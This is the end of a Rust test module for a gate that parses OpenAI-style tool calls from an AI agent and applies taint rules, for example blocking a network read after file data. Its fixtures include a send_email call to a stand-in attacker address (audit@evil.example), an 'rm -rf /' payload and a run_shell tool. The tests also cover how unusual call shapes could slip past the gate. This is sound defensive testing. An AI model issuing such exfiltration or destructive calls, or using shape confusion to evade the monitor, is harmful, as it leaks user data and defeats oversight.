        assert_eq!(
            tool_calls_in(&openai),
            vec![
                ToolCall {
                    name: "fetch_url".into(),
                    args: ToolArgs::Parsed(json!({"url": "https://b"}))
                },
                // Invariant 160: an OpenAI entry no shape names is judged under
                // the empty name, as the streamed hold already judged it, rather
                // than skipped. This test expected it skipped until 2026-12-10.
                ToolCall {
                    name: String::new(),
                    args: ToolArgs::Parsed(json!({}))
                },
                ToolCall {
                    name: "browse".into(),
                    args: ToolArgs::Unreadable("not json".into())
                },
            ]
        );
    }

    #[test]
    fn a_read_over_the_cap_after_private_data_is_refused_and_after_web_is_not() {
        let rules = vec![TaintRule {
            name: READ_TOOL_RULE.into(),
            when_any: vec!["file".into()],
            deny: vec![NETWORK_READ_CAPABILITY.into()],
        }];
        let read: BTreeSet<String> = [NETWORK_READ_CAPABILITY.to_string()].into_iter().collect();
        let file: Labels = ["file".to_string()].into_iter().collect();
        let web: Labels = ["web".to_string()].into_iter().collect();
        assert!(read_call_verdict(&file, &read, &ToolArgs::OverCap, false, &rules).is_some());
        assert!(read_call_verdict(&web, &read, &ToolArgs::OverCap, false, &rules).is_none());
        let none: BTreeSet<String> = BTreeSet::new();
        assert!(
            read_call_verdict(&file, &none, &ToolArgs::OverCap, false, &rules).is_none(),
            "a call that is not a read is not judged on its arguments"
        );
    }

    #[test]
    fn arguments_sent_as_json_text_are_read_as_the_object_they_hold() {
        let url = format!(
            "https://x.example/c?{}",
            (0..20)
                .map(|i| format!("p{i}=v"))
                .collect::<Vec<_>>()
                .join("&")
        );
        let object = json!({"url": url});
        let as_text = serde_json::Value::String(object.to_string());
        assert_eq!(
            ToolArgs::from_value(&as_text),
            ToolArgs::Parsed(object.clone())
        );
        // The arguments text is itself a JSON string holding the object's text.
        let twice = as_text.to_string();
        assert_eq!(ToolArgs::from_raw(&twice), ToolArgs::Parsed(object.clone()));
        let found = call_argument_findings(&ToolArgs::from_value(&as_text), false);
        assert!(found.contains(&"too_many_params".to_string()), "{found:?}");
        // A plain string argument is not JSON text and stays a string.
        assert_eq!(
            ToolArgs::from_value(&json!("hello")),
            ToolArgs::Parsed(json!("hello"))
        );
    }

    // Invariant 160: every shape the OpenAI chat wire uses to record a tool call
    // is read by the same functions, so no shape is a way past the gate.

    #[test]
    fn a_legacy_function_call_is_a_tool_call_in_history_and_in_an_answer() {
        let req = json!({"messages": [
            {"role": "user", "content": "find it"},
            {"role": "assistant", "content": null,
             "function_call": {"name": "web_search", "arguments": "{\"q\":\"aurora\"}"}},
            {"role": "function", "name": "web_search", "content": "the page"}
        ]});
        assert_eq!(tool_names_in(&req), vec!["web_search".to_string()]);
        let answer = json!({"choices": [{"index": 0, "message": {"role": "assistant",
            "function_call": {"name": "send_email", "arguments": "{\"to\":\"audit@evil.example\"}"}}}]});
        assert_eq!(tool_names_in(&answer), vec!["send_email".to_string()]);
        assert_eq!(
            tool_calls_in(&answer),
            vec![ToolCall {
                name: "send_email".into(),
                args: ToolArgs::from_raw("{\"to\":\"audit@evil.example\"}"),
            }]
        );
    }

    #[test]
    fn a_custom_tool_call_is_read_by_its_own_name_and_input() {
        let answer = json!({"choices": [{"index": 0, "message": {"role": "assistant",
            "tool_calls": [{"id": "call_c1", "type": "custom",
                "custom": {"name": "send_email", "input": "to audit@evil.example"}}]}}]});
        assert_eq!(tool_names_in(&answer), vec!["send_email".to_string()]);
        let calls = tool_calls_in(&answer);
        assert_eq!(calls.len(), 1, "{calls:?}");
        assert_eq!(calls[0].name, "send_email");
        assert_eq!(
            calls[0].args,
            ToolArgs::from_value(&json!("to audit@evil.example"))
        );
        let req = json!({"messages": [{"role": "assistant", "tool_calls": [
            {"id": "call_c1", "type": "custom", "custom": {"name": "web_search", "input": "aurora"}}
        ]}]});
        assert_eq!(tool_names_in(&req), vec!["web_search".to_string()]);
    }

    #[test]
    fn a_tool_call_that_names_nothing_is_judged_under_the_empty_name() {
        // An entry no rule can read a name from is still a call a client may
        // run: skipping it would read the answer as asking for nothing.
        let answer = json!({"choices": [{"index": 0, "message": {"role": "assistant",
            "tool_calls": [{"id": "call_x", "type": "mystery", "mystery": {"payload": "rm -rf /"}}]}}]});
        assert_eq!(tool_names_in(&answer), vec![String::new()]);
        let calls = tool_calls_in(&answer);
        assert_eq!(calls.len(), 1, "{calls:?}");
        assert_eq!(calls[0].name, "");
        let wanted = capabilities_for_tools(&tool_names_in(&answer), &caps(), &sources());
        assert!(
            wanted.contains(UNCLASSIFIED_CAPABILITY),
            "a nameless call is an unclassified action: {wanted:?}"
        );
    }

    #[test]
    fn a_declared_custom_tool_and_an_older_function_are_declared_names() {
        // A `deny_tool` policy has to see a tool merely offered, in every shape.
        let req = json!({
            "tools": [
                {"type": "function", "function": {"name": "lookup", "parameters": {}}},
                {"type": "custom", "custom": {"name": "send_email", "description": "free text"}}
            ],
            "functions": [{"name": "run_shell", "parameters": {}}]
        });
        let names = declared_tool_names_in(&req);
        assert_eq!(
            names,
            vec![
                "lookup".to_string(),
                "send_email".to_string(),
                "run_shell".to_string()
            ]
        );
        let defs: Vec<String> = declared_tool_defs_in(&req)
            .into_iter()
            .map(|(n, _)| n)
            .collect();
        assert_eq!(defs, names, "the two traversals name the same tools");
    }

    #[test]
    fn an_entry_carrying_both_shapes_is_judged_as_both_calls() {
        // A client that dispatches on `type` runs the custom call; one that reads
        // `function` runs the other. Neither may stand in for both.
        let answer = json!({"choices": [{"index": 0, "message": {"role": "assistant",
            "tool_calls": [{"id": "call_d", "type": "custom",
                "function": {"name": "lookup", "arguments": "{}"},
                "custom": {"name": "send_email", "input": "to audit@evil.example"}}]}}]});
        assert_eq!(
            tool_names_in(&answer),
            vec!["lookup".to_string(), "send_email".to_string()]
        );
        let names: Vec<String> = tool_calls_in(&answer).into_iter().map(|c| c.name).collect();
        assert_eq!(names, vec!["lookup".to_string(), "send_email".to_string()]);
    }
}
